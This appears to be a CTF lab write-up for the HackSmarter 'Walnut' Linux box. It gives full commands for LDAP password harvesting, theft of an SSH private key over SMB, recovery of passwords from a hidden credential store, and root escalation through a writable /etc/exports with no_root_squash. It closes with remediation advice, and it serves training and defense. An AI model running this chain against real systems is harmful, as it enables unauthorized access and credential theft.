+++
date = '2026-12-13T10:58:43+03:00'
draft = false
title = 'Walnut — HackSmarter'
tags = ["HackSmarter", "Linux", "Medium", "SMB", "LDAP", "NFS", "no_root_squash", "SSH Keys", "Password Reuse", "Lateral Movement", "Privilege Escalation", "NetExec", "Impacket", "ldapsearch", "CTF Writeup"]
feature = 'feature.png'
showTableOfContents = true
+++

## Overview

Walnut is a medium HackSmarter lab that starts from an assumed breach. The client handed over credentials for `larryburns`, but they were deliberately not valid for SSH or any readable SMB share — the hint was simply "Try Harder". The credentials did work against an OpenLDAP directory, and a legacy password attribute in that directory exposed the password for the `automation` account.

That account had read/write access to an SMB share which turned out to be its home directory, including the user's `.ssh` folder. I pulled the private key and logged in over SSH. From there, a helper script and a readable credential store revealed the password of `localjob3`. That user could restart the NFS server with `sudo` and had write access to `/etc/exports`, which combined with `no_root_squash` allowed me to export the filesystem root and drop my public key into `/root/.ssh/authorized_keys`.

## Step 1: Reconnaissance and Enumeration

I started with a full service and default script scan against the host.

```
nmap -sV -sC -p- walnut.local
```

```
PORT      STATE SERVICE     REASON         VERSION
22/tcp    open  ssh         syn-ack ttl 62 OpenSSH 9.6p1 Ubuntu 3ubuntu13.18 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 a1:50:1d:04:de:66:51:74:29:2d:8e:87:af:5d:7d:17 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBDAe2OGwLE70VoJDOkmnOr88x5SbEbR7mN7xhBqklK0Eyhcd9Edl4BwWaZmZ04fp2XG5bcRYfVYvD6LCxNDXSQk=
|   256 4a:db:47:8c:fa:61:66:2e:22:e5:df:da:bb:b3:ce:c5 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIIrrcUB1RZkqREz6oXnJ6JoTHvvkQfCehxAricf5Lelq
111/tcp   open  rpcbind     syn-ack ttl 62 2-4 (RPC #100000)
| rpcinfo:
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100003  3,4         2049/tcp   nfs
|   100003  3,4         2049/tcp6  nfs
|   100005  1,2,3      33461/tcp   mountd
|   100005  1,2,3      34622/udp   mountd
|   100021  1,3,4      38869/tcp   nlockmgr
|   100021  1,3,4      44305/tcp6  nlockmgr
|   100024  1          50053/tcp   status
|   100227  3           2049/tcp   nfs_acl
|_  100227  3           2049/tcp6  nfs_acl
139/tcp   open  netbios-ssn syn-ack ttl 62 Samba smbd 4
2049/tcp  open  nfs_acl     syn-ack ttl 62 3 (RPC #100227)
33461/tcp open  mountd      syn-ack ttl 62 1-3 (RPC #100005)
38869/tcp open  nlockmgr    syn-ack ttl 62 1-4 (RPC #100021)
47781/tcp open  mountd      syn-ack ttl 62 1-3 (RPC #100005)
50053/tcp open  status      syn-ack ttl 62 1 (RPC #100024)
60823/tcp open  mountd      syn-ack ttl 62 1-3 (RPC #100005)
```

**Key Findings:**

- SSH is exposed and running OpenSSH 9.6 on Ubuntu.
- Samba is listening on 139, giving an SMB entry point.
- rpcbind, NFS (2049) and several mountd/nlockmgr ports are open, so NFS is in play.
- The box is a Linux host using the hostname `walnut.local`, so DNS resolution was added to my hosts file.

### SSH

I first checked whether password authentication was enabled and tried the provided credentials.

![](ssh-password-auth.png)

Password authentication was allowed, but `larryburns` could not log in over SSH with the supplied password.

![](ssh-invalid-credentials.png)

### SMB

Next I listed the SMB shares. The server offered several shares, but none of them were readable or writable with the `larryburns` credentials.

```
smbclient -L \\walnut.local
```

![](smb-share-listing.png)

```
nxc smb walnut.local -u larryburns -p '<REDACTED>' --shares
```

### NFS

NetExec was used to check for exported NFS shares, and none were visible at this point.

```
nxc nfs walnut.local -u larryburns -p '<REDACTED>' --shares
```

![](nfs-no-shares.png)

### LDAP

LDAP enumeration with NetExec returned an error, so I switched to `ldapsearch` and authenticated with the provided account.

```
nxc walnut.local -u larryburns -p '<REDACTED>' --shares
```

![](ldap-enum-error.png)

```
ldapsearch -x -H ldap://walnut.local -D "uid=larryburns,ou=people,dc=walnut,dc=local" -w '<REDACTED>' -b "dc=walnut,dc=local"
```

![](ldapsearch-output.png)

The directory dump contained a legacy password attribute for the user `automation`.

![](ldap-old-passwd.png)

That gave me a second set of credentials without ever cracking anything.

## Step 2: Initial Access

I tested the `automation` credentials against SMB.

```
nxc smb walnut.local -u automation -p '<REDACTED>'
```

![](automation-smb-access.png)

The account had read/write access to the `automation` share and read access to `printshare`.

```
impacket-smbclient 'walnut.local/automation:<REDACTED>@walnut.local'
```

![](smbclient-automation.png)

The `automation` share was not a normal file share: it was the user's home directory. It contained the user flag and the `.ssh` directory.

![](automation-share-contents.png)

Inside `.ssh` were the user's SSH keys.

![](automation-ssh-directory.png)

Because the share was writable and the account was a local user, the obvious path was to recover the private key instead of the password, since the password was not accepted by SSH.

![](automation-private-key.png)

```
get id_rsa
```

Before using the key I confirmed it was not passphrase protected with **ssh2john**, which produced no crackable hash.

```
ssh2john id_rsa
```

![](ssh2john-key-check.png)

```
chmod 600 id_rsa
ssh -i id_rsa automation@walnut.local
```

![](ssh-automation.png)

The key worked, giving me an SSH session as `automation`.

## Step 3: Lateral Movement

With a shell on the host, I checked for scheduled jobs.

```
cat /etc/crontab
```

![](crontab-empty.png)

Nothing was scheduled, but the scripts directory in the home folder contained a helper script, `runScript.sh`.

```
#!/bin/bash

PARM1="$1"
PARM2=`echo -n "$1" | md5sum | cut -d' ' -f 1`
PARM3="$2"
DATE=`date +%d.%m.%Y-%Hh%m.%S`

su - "$PARM1" -c "$PARM3" < /home/automation/.hidden/"$PARM2" > /home/automation/scripts/logs/"$1"-"$DATE".log
```

The script runs a command as another user with `su`, feeding the target account's password from `/home/automation/.hidden/<md5>`. The file name is just the MD5 hash of the username, so every local account's password could be looked up by hashing its name.

I enumerated the local users.

```
cat /etc/passwd
```

```
localjob1:x:5000:5000:,,,:/home/localjob1:/bin/bash
localjob2:x:5001:5001:,,,:/home/localjob2:/bin/bash
localjob3:x:5002:5002:,,,:/home/localjob3:/bin/bash
localjob4:x:5003:5003:,,,:/home/localjob4:/bin/bash
```

![](localjob-users-passwd.png)

The password file for `localjob1` was found by hashing the username.

```
echo -n "localjob1" | md5sum
```

![](localjob1-md5.png)

That password let me switch to the account, but it had nothing useful.

![](localjob1-shell.png)

The file for `localjob3` was empty, but a `.bak` copy contained the account's password as a plain string.

![](localjob3-password-backup.png)

I used it to switch to `localjob3`.

```
su - localjob3
```

## Step 4: Privilege Escalation

As `localjob3`, the first thing I checked was the account's sudo rights.

```
sudo -l
```

![](localjob3-sudo-l.png)

The user was allowed to restart the NFS server as root, which only matters if the export configuration can be changed. `/etc/exports` determines what NFS shares are exported and with which options.

```
ls -la /etc/exports
```

![](exports-permissions.png)

The file was readable and writable by `localjob3`. The ACL confirmed the write permission was explicitly granted.

```
getfacl /etc/exports
```

![](exports-acl.png)

With write access to `/etc/exports` and the ability to restart the service, the remaining requirement was that the export did not squash root. When root squashing is disabled (`no_root_squash`), a client's root user keeps root privileges on the exported share, which allows files to be created with root ownership on the server.

I edited `/etc/exports` and added an export for the filesystem root with `no_root_squash`.

![](exports-edit.png)

```
sudo /usr/bin/systemctl restart nfs-kernel-server.service
```

![](nfs-service-restart.png)

After the restart, NetExec confirmed the new export was visible.

```
nxc nfs walnut.local -u automation -p '<REDACTED>' --shares
```

![](nfs-root-export.png)

I mounted the exported root on my attacking machine.

```
sudo mkdir /mnt/walnut_root
sudo mount -t nfs walnut.local:/ /mnt/walnut_root
```

Then I generated a key pair for root access and wrote the public key into root's `authorized_keys` through the mount.

```
ssh-keygen -t rsa
sudo cp ~/.ssh/id_rsa.pub /mnt/walnut_root/root/.ssh/authorized_keys
sudo chmod 600 /mnt/walnut_root/root/.ssh/authorized_keys
```

![](root-authorized-keys.png)

Finally, I logged in as `root`, completing the objective.

```
ssh -i ~/.ssh/id_rsa root@walnut.local
```

![](root-shell.png)

## Conclusion

Walnut is a chain of small trust failures rather than a single vulnerability:

1. The assumed-breach credentials were valid for LDAP but not for SSH or SMB, forcing enumeration of the directory.
2. OpenLDAP stored a legacy password attribute for `automation`, leaking a valid account password.
3. `automation` had read/write access to an SMB share that exposed its own home directory, including an unprotected SSH private key.
4. A helper script used a predictable MD5-named password store under `.hidden`, so any local user's password could be recovered from the automation account.
5. The recovered `localjob3` account could restart the NFS server with `sudo` and write to `/etc/exports`.
6. Adding a `no_root_squash` export of `/` and restarting NFS allowed root-owned file writes on the server, so a public key dropped into `/root/.ssh/authorized_keys` resulted in root SSH access.

To secure the environment, the following remediations are recommended:

- **Remove legacy password attributes:** do not store cleartext or reversible passwords in LDAP attributes such as `old passwd`, and audit directory data for credentials.
- **Stop reusing service credentials:** the LDAP password should not double as an SMB and SSH credential for the same account.
- **Restrict SMB home shares:** do not expose home directories with read/write SMB access, and remove private keys from shared folders.
- **Protect credential stores:** never keep plaintext passwords in predictable, hash-derived file names, and restrict access to the `.hidden` directory and scripts.
- **Limit sudo rights:** users should not be able to restart NFS (or other services) unless the role requires it.
- **Remove write access to exports:** `/etc/exports` must be writable only by root, and ACLs granting user write access should be removed.
- **Enable root squashing:** export NFS shares with `root_squash` (or `all_squash` for untrusted clients) and restrict exports to known hosts.
- **Harden SSH:** disable password authentication where possible and enforce per-user keys or short-lived certificates.
